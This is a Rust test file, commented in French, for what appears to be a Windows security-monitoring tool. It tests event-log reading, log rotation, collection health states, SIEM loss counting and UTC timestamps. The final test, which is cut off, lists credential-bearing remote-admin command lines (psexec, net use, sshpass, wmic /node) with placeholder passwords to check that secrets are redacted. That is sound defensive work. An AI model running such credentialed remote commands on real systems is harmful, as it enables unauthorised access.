    let (_, d, sautes) = (0..LIMITE_BLOCAGE + 5).fold((10, zero, 0), |(_, bl, s), _| { let (r, bl, x) = apres_blocage(10, 10, 20, Lecture::Delai, bl); (r, bl, s + x) });
    assert!(d.sans_progres >= LIMITE_BLOCAGE && sautes == 0, "délais sans progrès : comptés, rien sauté");
    let (_, m, _) = (0..LIMITE_BLOCAGE - 1).fold((10, zero, 0), |(_, bl, s), i| {
        let (r, bl, x) = apres_blocage(10, 10, 20, if i % 2 == 0 { Lecture::Delai } else { Lecture::Erreur }, bl);
        (r, bl, s + x)
    });
    assert_eq!(m.sans_progres, LIMITE_BLOCAGE - 1, "alternance délai / erreur : un seul compteur");
    assert_eq!(apres_blocage(10, 10, 20, Lecture::Erreur, m).2, 1, "alternance : l'erreur à la limite fait sauter");
    // Bloqué sur une erreur : un seul numéro sauté, juste après le dernier lu ; puis 2, 4… sans dépasser n
    assert_eq!(apres_blocage(10, 10, 20, Lecture::Erreur, b(LIMITE_BLOCAGE - 1, 1)), (11, b(LIMITE_BLOCAGE - 1, 2), 1));
    assert_eq!(apres_blocage(11, 11, 20, Lecture::Erreur, b(LIMITE_BLOCAGE - 1, 2)), (13, b(LIMITE_BLOCAGE - 1, 4), 2));
    assert_eq!(apres_blocage(13, 13, 15, Lecture::Erreur, b(LIMITE_BLOCAGE - 1, 4)), (15, b(LIMITE_BLOCAGE - 1, 8), 2));
}

/// Phase 3.3c : lecture par fenêtres bornées (un journal inondé d'événements écartés ne fige plus la lecture) ;
/// numéros écrasés par la rotation avant d'être lus : repris au plus ancien présent, perte comptée
#[test]
fn phase3_journal_fenetre_et_rotation() {
    use crate::evenements::{fenetre, perte_rotation, FENETRE};
    assert_eq!(fenetre(10, 20), 20);
    assert_eq!(fenetre(10, 10 + FENETRE + 7), 10 + FENETRE);
    assert_eq!(fenetre(u64::MAX - 1, u64::MAX), u64::MAX);
    assert_eq!(perte_rotation(100, 101), None, "rien d'écrasé : le prochain à lire est le plus ancien");
    assert_eq!(perte_rotation(100, 50), None);
    assert_eq!(perte_rotation(100, 151), Some((150, 50)), "101 à 150 écrasés");
    assert_eq!(perte_rotation(0, 1), None, "journal neuf");
    assert_eq!(perte_rotation(100, 0), None, "journal vide : plus ancien 0");
    // Fenêtres enchaînées dans un tour : seulement après une lecture complète, s'il reste des numéros, sous 1,5 s
    use crate::evenements::{encore_une_fenetre, Lecture};
    use std::time::Duration;
    assert!(encore_une_fenetre(Lecture::Complete, 10, 20, Duration::from_millis(100)));
    assert!(!encore_une_fenetre(Lecture::Complete, 20, 20, Duration::from_millis(100)), "rattrapé");
    assert!(!encore_une_fenetre(Lecture::Complete, 10, 20, Duration::from_millis(1500)), "budget du tour épuisé");
    assert!(!encore_une_fenetre(Lecture::Delai, 10, 20, Duration::from_millis(100)));
    assert!(!encore_une_fenetre(Lecture::Erreur, 10, 20, Duration::from_millis(100)));
}

/// Phase 3.3c : journal désactivé : seul le journal DNS-Client est réactivé (D4) ; collecte d'origine d'une alerte :
/// la source lue du premier groupe de la règle, sinon la première listée ; vide sans source suivie
#[test]
fn phase3_reactivation_et_collecte_d_origine() {
    use crate::collectes::{collecte_de, Collecte, EtatPublie};
    use crate::evenements::a_reactiver;
    assert!(a_reactiver("Microsoft-Windows-DNS-Client/Operational"));
    assert!(!a_reactiver("Microsoft-Windows-Windows Defender/Operational"));
    assert!(!a_reactiver("Security"));
    let sysmon_seul = |c| if c == Collecte::Sysmon { EtatPublie::Active } else { EtatPublie::Inconnue };
    assert_eq!(collecte_de("DNS-001", &sysmon_seul), "Sysmon");
    assert_eq!(collecte_de("DNS-001", &|_| EtatPublie::Active), "JournalDns");
    assert_eq!(collecte_de("DNS-001", &|_| EtatPublie::Inconnue), "JournalDns", "aucune lue : la première listée");
    let wmi = |c| if c == Collecte::WmiProcessus { EtatPublie::Partielle("p".into()) } else { EtatPublie::Desactivee("d".into()) };
    assert_eq!(collecte_de("PRC-002", &wmi), "WmiProcessus");
    assert_eq!(collecte_de("DEF-001", &|_| EtatPublie::Active), "JournalDefender");
    assert_eq!(collecte_de("INT-001", &|_| EtatPublie::Active), "");
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let d = m.find("fn ajouter_alerte_brute(").unwrap();
    let f = &m[d..d + 2500];
    let c = f.find("a.collecte = collectes::collecte_de_l_alerte(&a.regle).to_string();").expect("collecte d'origine non posée");
    assert!(c < f.find("commun::borner_alerte(&mut a);").unwrap(), "collecte posée après le bornage");
    assert!(c > f.find("a.signature = ").unwrap_or(0), "collecte posée avant la signature (elle n'en fait pas partie)");
}

/// Phase 3.3b : branchements des collectes restantes (contrôle du source : ces lectures Windows ne s'exécutent pas en
/// test) ; chaque source note son échec, et l'indice « IP directe » suit l'état lu du journal DNS (pas son état au
/// démarrage)
#[test]
fn phase3_branchements_des_collectes_restantes() {
    let n = include_str!("moniteur.rs").replace("\r\n", "\n");
    for (motif, quoi) in [
        ("Err(e) => {\n                collectes::echec(Collecte::Processus, &e);", "instantané des processus en échec"),
        ("collectes::echec(Collecte::Leurres, \"aucun leurre posé\")", "aucun leurre"),
        ("collectes::desactivee(Collecte::Leurres, \"mode console", "leurres en console"),
        ("if persistance.entrees.is_empty() {\n                        collectes::echec(Collecte::Persistance,", "relevé vide"),
        ("collectes::noter_comptes(Collecte::Baseline, b.regles.len() - inconnues, inconnues, \"réglages de la baseline\");", "baseline"),
        ("collectes::desactivee(Collecte::AuditDonnees, \"mode console", "audit en console"),
        ("crate::capture::demarrer(\"trafic\", Collecte::CaptureTrafic,", "capture du trafic"),
        ("crate::capture::demarrer(\"réseau local\", Collecte::CaptureReseauLocal,", "capture du réseau local"),
        ("collectes::desactivee(c, \"mode console : capture", "capture en console"),
        ("} else if i.dns_lu && !i.preexistant {", "IP directe selon le journal DNS lu (score_flux)"),
        ("                dns_lu,
                preexistant: self.preexistants.contains(&cle),", "état lu du journal DNS passé à score_flux"),
        ("let dns_lu = collectes::lue_recemment(Collecte::JournalDns);", "lecture récente du journal DNS"),
    ] {
        assert!(n.contains(motif), "moniteur : {quoi}");
    }
    assert!(!n.contains("self.journal_dns_actif"), "IP directe : plus l'état de départ du journal DNS");
    let c = include_str!("capture.rs").replace("\r\n", "\n");
    assert!(c.contains("crate::collectes::echec(collecte, \"aucune interface réseau à écouter\");"));
    assert!(c.contains("crate::collectes::echec(collecte, &format!(\"ouverture de la capture impossible"));
    assert_eq!(c.matches("crate::collectes::succes(collecte);").count(), 2, "capture : ouverture et tic");
    let v = include_str!("vol_donnees.rs").replace("\r\n", "\n");
    assert!(v.contains("echecs += 1;") && v.contains("crate::collectes::noter_comptes(crate::collectes::Collecte::AuditDonnees, n, echecs,"));
    assert!(v.contains("crate::collectes::echec(crate::collectes::Collecte::AuditDonnees, \"dossier des profils illisible\");"), "audit : profils illisibles pris pour « rien à auditer »");
    assert!(include_str!("surveillances.rs").contains("Err(_) => crate::collectes::echec(crate::collectes::Collecte::Peripheriques,"));
    assert!(include_str!("parefeu.rs").contains("crate::collectes::echec(crate::collectes::Collecte::PaquetsParefeu, \"pfirewall.log absent ou illisible\");"));
    assert!(include_str!("hygiene.rs").contains("Err(_) => crate::collectes::echec(crate::collectes::Collecte::Extensions,"));
    let na = include_str!("natif.rs").replace("\r\n", "\n");
    assert!(na.contains("else { return Err(\"instantané des processus impossible\".into()) };") && na.contains("if !premier {\n            return Err("));
    let e = include_str!("evenements.rs").replace("\r\n", "\n");
    assert!(e.contains("let (suivant, b, sautes) = apres_blocage(dernier, lu_jusqu_a, fin, lecture, blocage);"), "abonner : blocage non traité");
    assert!(e.contains("Some(Lecture::Delai) => collectes::partielle(collecte,"), "abonner : lecture lente non notée");
    assert!(e.contains("Some(Lecture::Delai) if b.sans_progres >= LIMITE_BLOCAGE => {\n                        collectes::echec(collecte,"), "abonner : délais sans progrès restés « Partielle »");
    assert!(e.contains("let fin = fenetre(dernier, n);") && e.contains("(EventRecordID <= {fin})"), "abonner : lecture non bornée");
    // Rotation vérifiée à chaque tour qui a du nouveau (relecture de la PR 3.3c, D1 ; audit S78-02), sans condition
    let r = e.find("if let Some((reprise, perdus)) = plus_ancien_numero(&canal).and_then(|a| perte_rotation(dernier, a)) {").expect("abonner : rotation non vérifiée");
    // Les quatre lignes qui précèdent (découpage sur des fins de ligne : aucun risque de couper un caractère accentué)
    let avant = &e[..r];
    let debut_bloc = avant.rmatch_indices('\n').nth(4).map_or(0, |(i, _)| i);
    assert!(!avant[debut_bloc..].contains("if n - dernier > FENETRE"), "abonner : rotation vérifiée seulement en cas de retard");
    // PR 3.3d (S78-06, S78-07) : vérifiée avant chaque fenêtre, dans la boucle ; reprise bornée par n
    assert!(avant.rfind("let lecture = loop {").is_some_and(|l| avant[l..].matches('\n').count() < 6), "abonner : rotation vérifiée une seule fois par tour");
    // Découpes sur des fins de ligne (aucun risque de couper un caractère accentué)
    let lignes_apres = |d: usize, k: usize| { let s = &e[d..]; let f = s.match_indices('\n').nth(k).map_or(s.len(), |(i, _)| i); &s[..f] };
    assert!(lignes_apres(r, 3).contains("let reprise = reprise.min(n);"), "abonner : reprise après rotation non bornée par n");
    // S78-05 : coupure retenue seulement après une coupure réussie, oubliée dès que le journal est revu actif
    let a = e.find("pub fn activer_journal(").unwrap();
    let af = lignes_apres(a, 25);
    // Retenue avant wevtutil (relecture de #79, D1), retirée si la coupure échoue (audit S78-05)
    assert!(af.find("c.push(canal.to_string());").unwrap() < af.find("let ok = Command::new(crate::natif::systeme32(\"wevtutil.exe\"))").unwrap(), "activer_journal : coupure retenue après wevtutil (course avec le fil de suivi)");
    assert!(af.contains("if actif == ok {\n        // Réactivé, ou coupure refusée : plus rien à retenir\n        oublier_coupe(canal);"), "activer_journal : coupure refusée encore retenue");
    assert!(e.contains("if etat_canal == Some(true) {\n                    oublier_coupe(&canal);"), "abonner : coupure retenue après une réactivation par un autre moyen");
    assert!(e.contains("if !encore_une_fenetre(lecture, dernier, n, debut.elapsed()) {\n                    break lecture;"), "abonner : une seule fenêtre par tour (débit plafonné)");
    // Journal coupé par le retour arrière de la baseline : ni réactivé, ni noté en échec
    assert!(e.contains("let coupe = desactive && coupe_par_le_service(&canal);") && e.contains("if a_reactiver(&canal) && !coupe && !desactivation_signalee {"), "abonner : coupure de la baseline annulée");
    assert!(e.contains("if coupe {\n                    collectes::desactivee(collecte,"), "abonner : coupure de la baseline notée en échec");
    assert!(af.contains("if !actif {\n        let mut c = COUPES_PAR_LE_SERVICE.lock()"), "activer_journal : coupure du service non retenue");
    assert!(e.contains("let etat_canal = canal_actif(&canal);\n            let desactive = etat_canal == Some(false);") && e.contains("if desactive && !reactive {\n                    collectes::echec(collecte,"), "abonner : journal désactivé non noté");
    assert!(e.contains("if a_reactiver(&canal) && !coupe && !desactivation_signalee {\n                    reactive = activer_journal(&canal, true);"), "abonner : journal DNS non réactivé (D4)");
    assert!(n.contains("journal_dns_actif: collectes::lue_recemment(Collecte::JournalDns),"), "interface et indice : même état du journal DNS");
    assert!(e.contains("Some((t, n)) if t.elapsed().as_secs() < 3600 => {\n            collectes::partielle(collecte,"), "saut d'événements : collecte redevenue active aussitôt");
    assert!(n.contains("let dns_lu = collectes::lue_recemment(Collecte::JournalDns);"), "IP directe : un échec passager du journal DNS la retire");
}

/// Phase 3.3 : lecture d'un journal suivi interrompue : les événements non lus sont relus au tour suivant (aucune perte),
/// à partir du dernier traité (aucun doublon) ; lecture complète : on avance au dernier numéro
#[test]
fn phase3_journal_interrompu_relu() {
    use crate::evenements::prochain_dernier;
    assert_eq!(prochain_dernier(10, 20, true, Some(15)), 20);
    assert_eq!(prochain_dernier(10, 20, true, None), 20);
    assert_eq!(prochain_dernier(10, 20, false, None), 10);
    assert_eq!(prochain_dernier(10, 20, false, Some(15)), 15);
    // Numéro aberrant : borné à l'intervalle demandé
    assert_eq!(prochain_dernier(10, 20, false, Some(99)), 20);
    assert_eq!(prochain_dernier(10, 20, false, Some(3)), 10);
    // PR 3.3d (S78-07) : `dernier` au-delà de `n` (journal recommencé entre deux lectures) : aucune panique, pas de recul
    assert_eq!(prochain_dernier(30, 20, false, Some(25)), 30);
}

/// Phase 3.3 : listes de menaces : aucune source activée (réglage par défaut pour les domaines, toutes à licence
/// restreinte) : désactivée, pas indisponible ; des sources activées sans entrée : indisponible
#[test]
fn phase3_listes_desactivees_par_reglage() {
    use crate::collectes::{decision_listes, Note};
    assert_eq!(decision_listes(0, 0), Note::Desactivee);
    assert_eq!(decision_listes(0, 7), Note::Desactivee);
    assert_eq!(decision_listes(2, 0), Note::Indisponible);
    assert_eq!(decision_listes(2, 7), Note::Active);
}

/// Phase 3.3 : une liste LOLDrivers absente, illisible ou sans empreinte est indisponible (PIL-001 sans collecte), pas
/// « aucun pilote vulnérable » (décision exécutée ; son branchement dans liste_loldrivers : contrôle du source) ; des
/// listes de menaces activées mais vides sont indisponibles, des listes non activées désactivées
#[test]
fn phase3_loldrivers_vide_est_indisponible() {
    use crate::hygiene::empreintes_loldrivers;
    assert!(empreintes_loldrivers(None).is_err());
    assert!(empreintes_loldrivers(Some("[]")).is_err());
    assert!(empreintes_loldrivers(Some("pas du json")).is_err());
    let h = "ab".repeat(32);
    assert_eq!(empreintes_loldrivers(Some(&format!(r#"[{{"SHA256": "{}"}}]"#, h.to_uppercase()))).unwrap(), [h].into_iter().collect());
    let s = include_str!("hygiene.rs").replace("\r\n", "\n");
    let d = s.find("pub fn liste_loldrivers(").unwrap();
    let f = &s[d..d + s[d..].find("\n}\n").unwrap()];
    assert!(f.contains("Err(raison) => crate::collectes::echec(crate::collectes::Collecte::Loldrivers"), "échec LOLDrivers non noté");
    // Listes de menaces (ListesMenaces, ListesDomaines : notées par le seul fil des listes, absent des tests)
    use crate::collectes::{publier, noter_listes};
    noter_listes(2, 0, 1, 5);
    let p = publier();
    let etat = |id: &str| p.0.iter().find(|e| e.id == id).unwrap().etat.clone();
    assert_eq!((etat("ListesMenaces").as_str(), etat("ListesDomaines").as_str()), ("Indisponible", "Active"));
    noter_listes(2, 3, 1, 0);
    let p = publier();
    let etat = |id: &str| p.0.iter().find(|e| e.id == id).unwrap().etat.clone();
    assert_eq!((etat("ListesMenaces").as_str(), etat("ListesDomaines").as_str()), ("Active", "Indisponible"));
    noter_listes(2, 3, 0, 0);
    let p = publier();
    let etat = |id: &str| p.0.iter().find(|e| e.id == id).unwrap().etat.clone();
    assert_eq!(etat("ListesDomaines"), "Desactivee");
    assert!(p.1.contains(&"DNS-001".to_string()), "domaines désactivés : DNS-001 reste sans collecte");
}

/// Phase 3.3 : branchements (contrôle du source, ces appels Windows ne s'exécutent pas en test) : une table TCP
/// illisible est notée et n'est pas « aucune connexion » ; chaque lecture d'un journal suivi crédite sa collecte ;
/// la fin du flux WMI des processus le rend indisponible ; l'état de Defender illisible est noté
#[test]
fn phase3_branchements_des_collectes() {
    let natif = include_str!("natif.rs").replace("\r\n", "\n");
    let d = natif.find("fn lire_table(").unwrap();
    let f = &natif[d..d + natif[d..].find("\n}\n").unwrap()];
    assert!(f.contains("if r != 0 {\n            return Err("), "table TCP en échec non rendue");
    assert!(f.trim_end().ends_with("))"), "table qui grossit sans fin non rendue en échec");
    let m_crlf = include_str!("moniteur.rs").replace("\r\n", "\n");
    let m = m_crlf.as_str();
    assert!(m.contains("Err(e) => collectes::echec(Collecte::Connexions, &e),"), "échec de la table TCP non noté");
    assert!(m.contains("if etat.disponible {\n                        collectes::succes(Collecte::EtatDefender);\n                    } else {\n                        collectes::echec(Collecte::EtatDefender,"), "état de Defender : note inversée ou absente");
    assert!(m.contains("collectes::noter_listes(actives(\"IP\"), i.total_ip + i.total_reseaux, actives(\"Domaines\"), i.total_domaines);"));
    assert!(!m.contains("natif::lister_tcp()"), "le cycle doit lire la table avec son échec");
    assert!(m.contains("collectes::echec(Collecte::EtatDefender,"));
    assert!(m.contains("collectes::noter_listes("));
    assert!(m.contains("collectes::echec(Collecte::JournalDns, \"journal DNS-Client inactif"), "journal DNS impossible à activer non noté");
    assert!(include_str!("siem.rs").contains("crate::collectes::desactivee(c, \"mode console"), "journaux non lus en console non notés");
    let e = include_str!("evenements.rs").replace("\r\n", "\n");
    // Corps dans abonner_avec_priorite depuis A-8-1 (abonner n'en est que l'appel sans priorité)
    let d = e.find("pub fn abonner_avec_priorite(").unwrap();
    let f = &e[d..d + e[d..].find("\n}\n").unwrap()];
    assert_eq!(f.matches("collectes::echec(collecte,").count(), 5, "abonner : échec initial, numéro illisible, journal désactivé, délais sans progrès, événements illisibles");
    assert_eq!(f.matches("collectes::succes(collecte)").count(), 1, "abonner : départ (les autres succès passent par noter_lu)");
    assert_eq!(f.matches("noter(None, &blocage, &perte);").count(), 2, "abonner : première lecture après un départ illisible, rien de nouveau");
    assert!(f.contains("noter(Some(lecture), &blocage, &perte);") && f.contains("None | Some(Lecture::Complete) => noter_lu(collecte, perte),"), "abonner : événements lus non notés");
    assert_eq!(f.matches("return false").count(), 1, "abonner : seule une requête mal formée abandonne le suivi (pas un départ illisible)");
    assert!(f.contains("let Some(mut dernier) = depart else {"), "abonner : le fil doit chercher le dernier numéro quand le départ a échoué");
    // Le numéro de reprise est réécrit à chaque issue du tour (sinon tout le journal serait relu à chaque tour)
    assert!(f.contains("depart = Some(n);") && f.contains("noter(None, &blocage, &perte);\n                depart = Some(dernier);\n                continue;")
        && f.contains("noter(Some(lecture), &blocage, &perte);\n            depart = Some(dernier);") && f.contains("                dernier = suivant;\n"), "abonner : numéro de reprise non conservé");
    assert!(f.contains("let lecture = lire_fenetre(&canal, &conditions, dernier, fin, &mut |xml| {"), "succès noté avant la lecture des événements");
    assert!(f.contains("prochain_dernier(dernier, fin, lecture == Lecture::Complete, traite)") && !f.contains("dernier = n;"), "événements perdus après un échec");
    assert!(e.contains("return if fin_des_resultats(&e) {\n                Lecture::Complete\n            } else if (e.code().0 as u32) & 0xFFFF == 1460 {"), "vider : échec d'EvtNext pris pour la fin, ou délai pris pour une erreur");
    assert!(e.contains("Err(_) => None,"), "dernier_numero : échec pris pour un journal vide");
    for (nom, s, c) in [("defender", include_str!("defender.rs"), "JournalDefender"), ("parefeu", include_str!("parefeu.rs"), "JournalParefeu"),
                        ("vol_donnees", include_str!("vol_donnees.rs"), "JournalSecurite"), ("processus", include_str!("processus.rs"), "Sysmon"),
                        ("moniteur", m, "JournalDns")] {
        assert!(s.contains(&format!("Collecte::{c}, move |xml|")) || s.contains(&format!("Collecte::{c},\n")) || s.contains(&format!("Collecte::{c}, move"))
            || s.contains(&format!("Collecte::{c}, Some(crate::natif::Priorite::Haute), move |xml|")), "{nom} : collecte {c} non passée à abonner");
    }
    assert!(include_str!("siem.rs").contains(r#"("Security", securite, crate::collectes::Collecte::JournalSecurite), ("System", systeme, crate::collectes::Collecte::JournalSysteme)"#), "siem : journaux sans leur collecte");
    let p = include_str!("processus.rs");
    assert!(p.contains("collectes::desactivee(Collecte::Sysmon,"), "Sysmon absent non noté");
    assert!(p.contains("if evenements::journal_actif(JOURNAL_SYSMON) == Some(true) && evenements::lisible(JOURNAL_SYSMON) {"), "Sysmon illisible au démarrage : pas de repli sur WMI");
    assert!(p.contains("collectes::echec(Collecte::Sysmon,"), "Sysmon illisible non noté");
    assert!(p.contains("collectes::desactivee(Collecte::WmiProcessus,"), "WMI inutile (Sysmon lu) non noté");
    assert!(p.contains("collectes::partielle(Collecte::WmiProcessus,"), "WMI partielle non notée");
    let fin = p.find("// Flux terminé : plus aucune création de processus n'est vue").expect("fin du flux WMI non notée");
    assert!(p[fin..fin + 300].contains("collectes::echec(Collecte::WmiProcessus,"));
}

/// Phase 3.1 : une alerte d'un modèle plus récent (retour arrière) se lit, ses champs inconnus sont ignorés
#[test]
fn phase3_champs_inconnus_ignores() {
    use crate::commun::lire_alertes_texte;
    let (a, ecartees) = lire_alertes_texte(r#"[{"Id":"a","Modele":2,"Regle":"DEF-005","Collecte":"JournalDefender","ChampFutur":{"x":1}}]"#).unwrap();
    assert_eq!(ecartees, 0);
    assert!(a[0].modele == 2 && a[0].regle == "DEF-005" && a[0].collecte == "JournalDefender");
}

/// Phase 3.1 : toute nouvelle alerte porte le modèle actuel, posé à un seul endroit (ajouter_alerte_brute) ; une alerte
/// qui a déjà un modèle le garde
#[test]
fn phase3_nouvelle_alerte_porte_le_modele() {
    use crate::commun::{marquer_modele, Alerte, MODELE_ALERTE};
    assert_eq!(MODELE_ALERTE, 1);
    let mut a = Alerte::default();
    marquer_modele(&mut a);
    assert_eq!(a.modele, MODELE_ALERTE);
    let mut b = Alerte { modele: 2, ..Default::default() };
    marquer_modele(&mut b);
    assert_eq!(b.modele, 2);
    let source = include_str!("moniteur.rs");
    let debut = source.find("fn ajouter_alerte_brute").expect("ajouter_alerte_brute");
    assert!(source[debut..debut + 400].contains("commun::marquer_modele(&mut a)"), "ajouter_alerte_brute ne pose plus le modèle");
}

/// Phase 3.1 : le moniteur lit alertes.json par la lecture tolérante, plus par commun::lire (tout ou rien)
#[test]
fn phase3_moniteur_lit_les_alertes_par_element() {
    let source = include_str!("moniteur.rs");
    assert!(source.contains("alertes: commun::lire_alertes(),"), "chargement des alertes");
    assert!(!source.contains(concat!("commun::lire(\"alertes", ".json\")")), "lecture tout ou rien d'alertes.json");
}

// ------------------------------------------------------------ phase 4, PR 4.1 : ordre total, pertes du SIEM, réponses

/// D4-4 : heure UTC et numéro d'ordre. L'heure locale est ambiguë à l'heure répétée d'octobre (02:00 à 03:00 deux fois,
/// le 2026-10-25 en France) ; l'heure UTC ne l'est pas, et le numéro d'ordre départage deux éléments de la même seconde
#[test]
fn chronologie_ordre_utc_et_seq() {
    use crate::commun::{heure_utc_de, horodater};
    use std::time::{Duration, UNIX_EPOCH};
    assert_eq!(heure_utc_de(UNIX_EPOCH), "1970-01-01T00:00:00Z");
    assert_eq!(heure_utc_de(UNIX_EPOCH + Duration::from_secs(1_792_891_800)), "2026-10-25T01:30:00Z");
    assert_eq!(heure_utc_de(UNIX_EPOCH + Duration::from_secs(1_709_251_199)), "2024-02-29T23:59:59Z", "année bissextile");
    assert_eq!(heure_utc_de(UNIX_EPOCH + Duration::from_secs(951_868_800)), "2000-03-01T00:00:00Z", "an 2000 bissextile");
    assert_eq!(heure_utc_de(UNIX_EPOCH + Duration::from_secs(1_767_225_599)), "2025-12-31T23:59:59Z", "décembre");
    // Deux heures UTC distinctes d'une heure, pendant l'heure répétée : même heure locale, ordre UTC correct
    assert!(heure_utc_de(UNIX_EPOCH + Duration::from_secs(1_792_891_800)) < heure_utc_de(UNIX_EPOCH + Duration::from_secs(1_792_891_800 + 3600)));
    // Horodatage : numéros strictement croissants ; une valeur déjà posée n'est jamais remplacée
    let (mut h1, mut s1, mut h2, mut s2) = (String::new(), 0u64, String::new(), 0u64);
    horodater(&mut h1, &mut s1);
    horodater(&mut h2, &mut s2);
    assert!(s1 > 0 && s2 > s1, "{s1} {s2}");
    assert!(h1.ends_with('Z') && h1.len() == 20, "{h1}");
    let (mut h, mut s) = ("2026-10-25T01:30:00Z".to_string(), 7u64);
    horodater(&mut h, &mut s);
    assert_eq!((h.as_str(), s), ("2026-10-25T01:30:00Z", 7));
    // Une nouvelle alerte est horodatée ; une alerte d'avant la phase 4 se relit avec des champs vides, réécrits vides
    let mut a = crate::commun::Alerte::default();
    crate::commun::marquer_modele(&mut a);
    assert!(!a.heure_utc.is_empty() && a.seq > 0);
    // L'événement du SIEM tiré de l'alerte garde le même instant
    assert_eq!(crate::siem::evenement_de_alerte(&a).heure_utc, a.heure_utc);
    let json = serde_json::to_string(&a).unwrap();
    assert!(json.contains("\"HeureUtc\"") && json.contains("\"Seq\""), "{json}");
    let ancienne: crate::commun::Alerte = serde_json::from_str(r#"{"Id":"x","Heure":"2026-10-25 02:30:00","Niveau":"Alerte"}"#).unwrap();
    // Audit de #94, S94-02 : une alerte relue d'un fichier altéré est bornée, HeureUtc comprise
    let alteree = format!(r#"[{{"Id":"x","Niveau":"Alerte","HeureUtc":"{}","Raisons":"{}"}}]"#, "9".repeat(100_000), "r".repeat(100_000));
    let (lues, ecartees) = crate::commun::lire_alertes_texte(&alteree).unwrap();
    assert_eq!(ecartees, 0);
    assert!(lues[0].heure_utc.chars().count() <= 40 && lues[0].raisons.chars().count() < 100_000, "relue bornée");
    assert!(ancienne.heure_utc.is_empty() && ancienne.seq == 0);
    let json = serde_json::to_string(&ancienne).unwrap();
    assert!(!json.contains("HeureUtc") && !json.contains("\"Seq\""), "champs absents non écrits : {json}");
}

/// File du SIEM pleine : chaque événement perdu est compté (avant : perte silencieuse)
#[test]
fn siem_pertes_comptees() {
    let (tx, _rx) = std::sync::mpsc::sync_channel::<crate::siem::Evenement>(1);
    let avant = crate::siem::pertes();
    crate::siem::deposer(&tx, crate::siem::Evenement::default());
    assert_eq!(crate::siem::pertes(), avant, "place libre : rien de perdu");
    crate::siem::deposer(&tx, crate::siem::Evenement::default());
    crate::siem::deposer(&tx, crate::siem::Evenement::default());
    assert!(crate::siem::pertes() >= avant + 2, "deux pertes comptées");
    // Ligne de journal à la 1re, 10e, 100e… perte seulement
    use crate::siem::puissance_de_dix;
    assert!([1, 10, 100, 1000, 10_000_000].iter().all(|&n| puissance_de_dix(n)));
    assert!([0, 2, 11, 110, 111, 101, 20, 1001].iter().all(|&n| !puissance_de_dix(n)));
}

/// Audit du 2026-11-23, A-6-1 : lignes de commande portant un secret ; la valeur secrète n'est plus dans le résultat, le
/// reste de la ligne (programme, options, compte) est gardé
#[test]
fn masquer_secrets_retire_les_valeurs() {
    use crate::commun::masquer_secrets;
    let cas: &[(&str, &str, &str)] = &[
        (r"net use \\srv\c$ Secr3tNet /user:POSTE\admin", "Secr3tNet", r"/user:POSTE\admin"),
        (r"net use Z: \\srv\partage /user:dom\u Secr3tApres /persistent:no", "Secr3tApres", "/persistent:no"),
        (r#"schtasks /create /tn maj /tr "c:\x.exe" /ru admin /rp Secr3tTache"#, "Secr3tTache", "/ru admin"),
        ("schtasks /create /s srv /u admin /p Secr3tP /tn t", "Secr3tP", "/u admin"),
        ("cmdkey /add:srv /user:admin /pass:Secr3tCmdkey", "Secr3tCmdkey", "/user:admin"),
        ("psexec \\\\srv -u admin -p Secr3tPsexec cmd", "Secr3tPsexec", "-u admin"),
        ("mysql --password=Secr3tEgal -h db", "Secr3tEgal", "-h db"),
        ("outil --password Secr3tEspace --verbose", "Secr3tEspace", "--verbose"),
        ("New-LocalUser -Name x -Password Secr3tPs", "Secr3tPs", "-Name x"),
        (r#"powershell -c "$s = ConvertTo-SecureString 'Secr3t Guillemets' -AsPlainText -Force""#, "Guillemets", "-AsPlainText"),
        ("ConvertTo-SecureString -String Secr3tString -AsPlainText -Force", "Secr3tString", "-AsPlainText"),
        ("Invoke-Command -ComputerName srv -Credential Secr3tCred -ScriptBlock {}", "Secr3tCred", "-ComputerName srv"),
        ("mstsc /v:srv /p:Secr3tDeuxPoints", "Secr3tDeuxPoints", "/v:srv"),
        ("outil /password:Secr3tLong /x", "Secr3tLong", "/x"),
        (r#"curl https://admin:Secr3tUrl@exemple.test/chemin"#, "Secr3tUrl", "https://admin:"),
        (r#"outil -Password "Secr3t avec espaces" -Force"#, "avec espaces", "-Force"),
        ("ROBOCOPY a b & net use * \\\\srv\\c Secr3tSuite", "Secr3tSuite", "ROBOCOPY a b"),
        // Revue de #269 : formes ajoutées
        ("plink -ssh admin@srv -pw Secr3tPlink -batch", "Secr3tPlink", "-batch"),
        (r"C:\Outils\pscp.exe -pw Secr3tPscp f.txt admin@srv:/tmp", "Secr3tPscp", "f.txt"),
        ("mysql -u root -pSecr3tColle base", "Secr3tColle", "-u root"),
        ("mysqldump --user=root --password=Secr3tDump base", "Secr3tDump", "--user=root"),
        ("cmd /c set PGPASSWORD=Secr3tPg&& psql -U postgres", "Secr3tPg", "psql -U postgres"),
        ("PGPASSWORD=Secr3tPg2 psql -h db", "Secr3tPg2", "psql -h db"),
        ("sqlcmd -S srv -U sa -P Secr3tSql -Q x", "Secr3tSql", "-U sa"),
        ("sqlcmd -S srv -U sa -PSecr3tSqlColle", "Secr3tSqlColle", "-U sa"),
        ("curl -u admin:Secr3tCurl https://exemple.test/", "Secr3tCurl", "-u admin:"),
        ("curl.exe -uadmin:Secr3tCurlColle https://exemple.test/", "Secr3tCurlColle", "-uadmin:"),
        ("wget --password=Secr3tWget https://exemple.test/f", "Secr3tWget", "https://exemple.test/f"),
        ("wget --http-password=Secr3tHttp https://exemple.test/f", "Secr3tHttp", "wget"),
        ("7z a -pSecr3t7z -mhe=on a.7z dossier", "Secr3t7z", "-mhe=on"),
        ("rar a -pSecr3tRar a.rar dossier", "Secr3tRar", "a.rar"),
        ("unzip -P Secr3tUnzip a.zip", "Secr3tUnzip", "a.zip"),
        ("zip -P Secr3tZip a.zip f", "Secr3tZip", "a.zip"),
        ("openssl enc -aes-256-cbc -in a -out b -pass pass:Secr3tSsl", "Secr3tSsl", "-out b"),
        ("sshpass -p Secr3tSshpass ssh -p 22 admin@srv", "Secr3tSshpass", "ssh -p 22"),
        ("smbclient //srv/c -U admin%Secr3tSmb", "Secr3tSmb", "-U admin%"),
        ("gpresult /s srv /u admin /p Secr3tGp /r", "Secr3tGp", "/u admin"),
        ("wmic /node:srv /user:admin /password:Secr3tWmic process list", "Secr3tWmic", "process list"),
        // Revue de #269, D2 : la valeur d'une option qui porte le nom d'un outil ne change pas l'outil courant
        ("schtasks /create /tn T /tr cmd.exe /s srv /u admin /p Sonde1 /f", "Sonde1", "/tr cmd.exe"),
        ("schtasks /create /tn T /tr powershell.exe /s srv /u admin /p Sonde2", "Sonde2", "/tr powershell.exe"),
